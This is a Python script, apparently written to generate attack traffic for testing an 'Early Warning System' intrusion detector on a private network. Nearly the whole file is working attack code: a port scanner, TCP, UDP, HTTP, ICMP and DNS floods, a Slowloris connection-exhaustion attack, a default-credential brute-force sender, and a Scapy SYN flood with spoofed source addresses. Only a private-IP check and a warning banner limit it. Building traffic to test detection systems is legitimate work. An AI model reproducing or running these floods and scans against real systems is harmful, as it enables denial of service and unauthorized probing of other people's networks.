"""
Windows-to-Windows Attack Testing Tool
=======================================
Run this script on the ATTACKER Windows machine to send attacks
to the VICTIM Windows machine running the Early Warning System.

⚠️  FOR EDUCATIONAL AND TESTING PURPOSES ONLY — USE ON YOUR OWN NETWORK ONLY

Usage:
    python windows_attacker.py --target 192.168.1.100
    python windows_attacker.py --target 192.168.1.100 --attack port_scan
    python windows_attacker.py --target 192.168.1.100 --attack all --duration 20
    python windows_attacker.py --target 192.168.1.100 --attack syn_flood --duration 30

Requirements:
    pip install requests scapy
    Run as Administrator for raw socket attacks (syn_flood, udp_flood)
"""

import argparse
import ipaddress
import random
import socket
import struct
import threading
import time
import sys
import os

# ── Optional imports ──────────────────────────────────────────────────────────
try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False
    print("[WARN] 'requests' not installed. HTTP attacks disabled. Run: pip install requests")

try:
    from scapy.all import IP, TCP, UDP, ICMP, send, RandShort
    HAS_SCAPY = True
except ImportError:
    HAS_SCAPY = False
    print("[WARN] 'scapy' not installed. Raw packet attacks disabled. Run: pip install scapy")

# ── Safety check ──────────────────────────────────────────────────────────────
SAFE_NETWORKS = [
    ipaddress.ip_network("127.0.0.0/8"),
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
]

def is_safe_target(ip: str) -> bool:
    try:
        ip_obj = ipaddress.ip_address(ip)
        return any(ip_obj in net for net in SAFE_NETWORKS)
    except ValueError:
        return False

# ── Logging ───────────────────────────────────────────────────────────────────
def log(tag: str, msg: str):
    print(f"[{tag}] {msg}")

# =============================================================================
# ATTACK 1 — PORT SCAN (no admin required)
# =============================================================================
def attack_port_scan(target: str, duration: int = 30):
    """Scan ports 1-1024 on target — pure Python, no admin needed."""
    log("PORT SCAN", f"Scanning {target} — ports 1 to 1024 for {duration}s")
    start = time.time()
    open_ports = []
    port = 1

    while time.time() - start < duration and port <= 1024:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.05)
            result = sock.connect_ex((target, port))
            if result == 0:
                open_ports.append(port)
                log("PORT SCAN", f"  OPEN → port {port}")
            sock.close()
        except Exception:
            pass
        port += 1

    log("PORT SCAN", f"Done. Open ports found: {open_ports if open_ports else 'None'}")
    return open_ports

# =============================================================================
# ATTACK 2 — TCP CONNECTION FLOOD (no admin required)
# =============================================================================
def attack_tcp_flood(target: str, port: int = 8000, duration: int = 30):
    """Rapid TCP connection attempts — pure Python, no admin needed."""
    log("TCP FLOOD", f"Flooding {target}:{port} for {duration}s")
    start = time.time()
    count = 0

    def _flood():
        nonlocal count
        while time.time() - start < duration:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.05)
                sock.connect_ex((target, port))
                sock.close()
                count += 1
            except Exception:
                pass

    threads = [threading.Thread(target=_flood, daemon=True) for _ in range(50)]
    for t in threads:
        t.start()

    while time.time() - start < duration:
        time.sleep(1)
        log("TCP FLOOD", f"  Packets sent: {count}")

    log("TCP FLOOD", f"Done. Total packets: {count}")

# =============================================================================
# ATTACK 3 — UDP FLOOD (no admin required)
# =============================================================================
def attack_udp_flood(target: str, duration: int = 30):
    """Rapid UDP packets to random ports — pure Python, no admin needed."""
    log("UDP FLOOD", f"Flooding {target} with UDP for {duration}s")
    start = time.time()
    count = 0

    while time.time() - start < duration:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            for _ in range(50):
                port = random.randint(1024, 65535)
                payload = random.randbytes(random.randint(512, 1400))
                sock.sendto(payload, (target, port))
                count += 1
            sock.close()
        except Exception:
            pass
        time.sleep(0.01)

    log("UDP FLOOD", f"Done. Total UDP packets: {count}")

# =============================================================================
# ATTACK 4 — HTTP FLOOD (requires requests)
# =============================================================================
def attack_http_flood(target: str, port: int = 8000, duration: int = 30):
    """Rapid HTTP GET/POST requests — requires 'requests' library."""
    if not HAS_REQUESTS:
        log("HTTP FLOOD", "Skipped — 'requests' not installed")
        return

    base_url = f"http://{target}:{port}"
    endpoints = ["/api/v1/health", "/api/v1/risk/current", "/", "/api/v1/attack/types"]
    log("HTTP FLOOD", f"Flooding {base_url} for {duration}s")
    start = time.time()
    count = 0
    errors = 0

    def _http_worker():
        nonlocal count, errors
        session = requests.Session()
        while time.time() - start < duration:
            try:
                url = base_url + random.choice(endpoints)
                session.get(url, timeout=1)
                count += 1
            except Exception:
                errors += 1

    threads = [threading.Thread(target=_http_worker, daemon=True) for _ in range(20)]
    for t in threads:
        t.start()

    while time.time() - start < duration:
        time.sleep(1)
        log("HTTP FLOOD", f"  Requests: {count}  Errors: {errors}")

    log("HTTP FLOOD", f"Done. Total requests: {count}")

# =============================================================================
# ATTACK 5 — SLOWLORIS (requires requests)
# =============================================================================
def attack_slowloris(target: str, port: int = 8000, duration: int = 30):
    """Slowloris — open many slow HTTP connections to exhaust server resources."""
    log("SLOWLORIS", f"Opening slow connections to {target}:{port} for {duration}s")
    start = time.time()
    sockets = []

    # Open many partial HTTP connections
    for _ in range(200):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(4)
            sock.connect((target, port))
            sock.send(f"GET / HTTP/1.1\r\nHost: {target}\r\n".encode())
            sockets.append(sock)
        except Exception:
            pass

    log("SLOWLORIS", f"Opened {len(sockets)} slow connections. Keeping alive...")

    while time.time() - start < duration:
        alive = []
        for sock in sockets:
            try:
                sock.send(b"X-Header: keep\r\n")  # Keep connection open without finishing
                alive.append(sock)
            except Exception:
                pass
        sockets = alive
        log("SLOWLORIS", f"  Active slow connections: {len(sockets)}")
        time.sleep(5)

    for sock in sockets:
        try:
            sock.close()
        except Exception:
            pass
    log("SLOWLORIS", "Done.")

# =============================================================================
# ATTACK 6 — BRUTE FORCE SIMULATION (no admin required)
# =============================================================================
def attack_brute_force(target: str, duration: int = 30):
    """Simulate brute-force attempts on common auth ports."""
    auth_ports = [22, 23, 3389, 21, 5900, 8000]
    passwords = ["admin", "password", "123456", "root", "admin123", "pass", "test", "guest"]
    usernames = ["admin", "root", "user", "administrator", "test", "guest"]

    log("BRUTE FORCE", f"Simulating brute force on {target} auth ports for {duration}s")
    start = time.time()
    attempts = 0

    while time.time() - start < duration:
        for port in auth_ports:
            for user in usernames[:2]:
                for pwd in passwords[:3]:
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(0.1)
                        sock.connect_ex((target, port))
                        # Send a fake auth payload
                        sock.send(f"USER {user}\r\nPASS {pwd}\r\n".encode())
                        sock.close()
                        attempts += 1
                    except Exception:
                        pass
        log("BRUTE FORCE", f"  Attempts so far: {attempts}")
        time.sleep(2)

    log("BRUTE FORCE", f"Done. Total attempts: {attempts}")

# =============================================================================
# ATTACK 7 — SYN FLOOD via Scapy (requires Admin + scapy)
# =============================================================================
def attack_syn_flood_scapy(target: str, port: int = 8000, duration: int = 30):
    """True SYN flood with spoofed source IPs using Scapy — requires Admin."""
    if not HAS_SCAPY:
        log("SYN FLOOD", "Scapy not installed — falling back to TCP flood")
        attack_tcp_flood(target, port, duration)
        return

    log("SYN FLOOD", f"SYN flooding {target}:{port} with spoofed IPs for {duration}s (requires Admin)")
    start = time.time()
    count = 0

    while time.time() - start < duration:
        try:
            src_ip = f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            pkt = IP(src=src_ip, dst=target) / TCP(
                sport=random.randint(1024, 65535),
                dport=port,
                flags="S",
                seq=random.randint(0, 2**32 - 1)
            )
            send(pkt, verbose=0)
            count += 1
        except Exception as e:
            log("SYN FLOOD", f"Error: {e}")
            break

        if count % 100 == 0:
            log("SYN FLOOD", f"  Sent {count} SYN packets")

    log("SYN FLOOD", f"Done. Total SYN packets: {count}")

# =============================================================================
# ATTACK 8 — ICMP FLOOD via Scapy (requires Admin + scapy)
# =============================================================================
def attack_icmp_flood(target: str, duration: int = 30):
    """ICMP (ping) flood using Scapy — requires Admin."""
    if not HAS_SCAPY:
        log("ICMP FLOOD", "Scapy not installed — skipped")
        return

    log("ICMP FLOOD", f"ICMP flooding {target} for {duration}s (requires Admin)")
    start = time.time()
    count = 0

    while time.time() - start < duration:
        try:
            pkt = IP(dst=target) / ICMP() / (b"X" * 1400)
            send(pkt, verbose=0)
            count += 1
        except Exception as e:
            log("ICMP FLOOD", f"Error: {e}")
            break

        if count % 100 == 0:
            log("ICMP FLOOD", f"  Sent {count} ICMP packets")

    log("ICMP FLOOD", f"Done. Total ICMP packets: {count}")

# =============================================================================
# ATTACK 9 — DNS FLOOD (no admin required)
# =============================================================================
def attack_dns_flood(target: str, duration: int = 30):
    """Flood target port 53 with fake DNS queries."""
    log("DNS FLOOD", f"DNS flooding {target}:53 for {duration}s")
    start = time.time()
    count = 0
    domains = ["google.com", "microsoft.com", "github.com", "facebook.com", "amazon.com"]

    def build_dns_query(domain: str) -> bytes:
        """Build a minimal DNS query packet."""
        txid = random.randint(0, 65535).to_bytes(2, 'big')
        flags = b'\x01\x00'
        qdcount = b'\x00\x01'
        ancount = b'\x00\x00'
        nscount = b'\x00\x00'
        arcount = b'\x00\x00'
        qname = b''
        for part in domain.split('.'):
            qname += bytes([len(part)]) + part.encode()
        qname += b'\x00'
        qtype = b'\x00\x01'   # A record
        qclass = b'\x00\x01'  # IN class
        return txid + flags + qdcount + ancount + nscount + arcount + qname + qtype + qclass

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    while time.time() - start < duration:
        try:
            domain = random.choice(domains)
            query = build_dns_query(domain)
            sock.sendto(query, (target, 53))
            count += 1
        except Exception:
            pass
        if count % 500 == 0:
            log("DNS FLOOD", f"  Sent {count} DNS queries")
    sock.close()
    log("DNS FLOOD", f"Done. Total DNS queries: {count}")

# =============================================================================
# ATTACK 10 — TRIGGER VIA API (if victim is running Early Warning System)
# =============================================================================
def attack_via_api(target: str, port: int = 8000, attack_type: str = "port_scan", duration: int = 30):
    """Trigger an attack via the Early Warning System's own API on the victim."""
    if not HAS_REQUESTS:
        log("API TRIGGER", "Skipped — 'requests' not installed")
        return

    url = f"http://{target}:{port}/api/v1/attack/start"
    payload = {
        "attack_type": attack_type,
        "target_ip": target,
        "duration": duration
    }
    log("API TRIGGER", f"Sending attack command to {url}")
    try:
        resp = requests.post(url, json=payload, timeout=5)
        log("API TRIGGER", f"Response {resp.status_code}: {resp.text[:200]}")
    except Exception as e:
        log("API TRIGGER", f"Failed: {e}")

# =============================================================================
# MAIN — Argument parsing and attack runner
# =============================================================================
ATTACKS = {
    "port_scan":   ("Port Scan (1-1024)",          attack_port_scan,      False),
    "tcp_flood":   ("TCP Connection Flood",         attack_tcp_flood,      False),
    "udp_flood":   ("UDP Flood",                    attack_udp_flood,      False),
    "http_flood":  ("HTTP Request Flood",           attack_http_flood,     False),
    "slowloris":   ("Slowloris",                    attack_slowloris,      False),
    "brute_force": ("Brute Force Simulation",       attack_brute_force,    False),
    "syn_flood":   ("SYN Flood (Scapy/Admin)",      attack_syn_flood_scapy,True),
    "icmp_flood":  ("ICMP Flood (Scapy/Admin)",     attack_icmp_flood,     True),
    "dns_flood":   ("DNS Query Flood",              attack_dns_flood,      False),
    "api_trigger": ("API-based Attack Trigger",     attack_via_api,        False),
}

def print_banner(target: str):
    print("=" * 60)
    print("  Windows-to-Windows Attack Testing Tool")
    print("  FOR EDUCATIONAL / TESTING PURPOSES ONLY")
    print("=" * 60)
    print(f"  Target : {target}")
    print(f"  Scapy  : {'Available' if HAS_SCAPY else 'Not installed'}")
    print(f"  Requests: {'Available' if HAS_REQUESTS else 'Not installed'}")
    print("=" * 60)

def run_attack(name: str, target: str, duration: int):
    label, func, needs_admin = ATTACKS[name]
    if needs_admin and not HAS_SCAPY:
        print(f"[SKIP] {label} — requires scapy (pip install scapy)")
        return
    print(f"\n>>> Starting: {label}")
    print("-" * 40)
    try:
        if name in ("tcp_flood", "http_flood", "slowloris", "api_trigger"):
            func(target, 8000, duration)
        else:
            func(target, duration)
    except KeyboardInterrupt:
        print(f"\n[{name}] Interrupted by user.")
    print(f">>> Finished: {label}\n")

def main():
    parser = argparse.ArgumentParser(
        description="Windows-to-Windows Attack Testing Tool",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python windows_attacker.py --target 192.168.1.100
  python windows_attacker.py --target 192.168.1.100 --attack port_scan
  python windows_attacker.py --target 192.168.1.100 --attack all --duration 20
  python windows_attacker.py --target 192.168.1.100 --attack syn_flood --duration 30
  python windows_attacker.py --list

Available attacks:
  port_scan, tcp_flood, udp_flood, http_flood, slowloris,
  brute_force, syn_flood, icmp_flood, dns_flood, api_trigger, all
        """
    )
    parser.add_argument("--target",   "-t", type=str, default="127.0.0.1", help="Target IP address")
    parser.add_argument("--attack",   "-a", type=str, default="port_scan",  help="Attack type or 'all'")
    parser.add_argument("--duration", "-d", type=int, default=30,           help="Duration in seconds (default 30)")
    parser.add_argument("--list",           action="store_true",            help="List all available attacks")
    args = parser.parse_args()

    if args.list:
        print("\nAvailable Attack Types:")
        print("-" * 50)
        for key, (label, _, admin) in ATTACKS.items():
            admin_note = " [requires Admin + scapy]" if admin else ""
            print(f"  {key:<15} — {label}{admin_note}")
        print()
        return

    if not is_safe_target(args.target):
        print(f"[ERROR] Target {args.target} is not allowed.")
        print("        Only private network IPs are permitted:")
        print("        127.x.x.x / 10.x.x.x / 172.16-31.x.x / 192.168.x.x")
        sys.exit(1)

    print_banner(args.target)

    if args.attack == "all":
        # Run all non-admin attacks sequentially (skip admin ones unless scapy available)
        safe_attacks = ["port_scan", "tcp_flood", "udp_flood", "http_flood",
                        "slowloris", "brute_force", "dns_flood"]
        print(f"\nRunning ALL attacks sequentially ({len(safe_attacks)} attacks, {args.duration}s each)")
        for name in safe_attacks:
            try:
                run_attack(name, args.target, args.duration)
                time.sleep(2)
            except KeyboardInterrupt:
                print("\n[!] Stopped by user.")
                break
    elif args.attack in ATTACKS:
        run_attack(args.attack, args.target, args.duration)
    else:
        print(f"[ERROR] Unknown attack: '{args.attack}'")
        print(f"Valid options: {', '.join(list(ATTACKS.keys()) + ['all'])}")
        sys.exit(1)

    print("\n[DONE] Attack testing complete.")
    print("Check your Early Warning System dashboard for detections.")

if __name__ == "__main__":
    main()
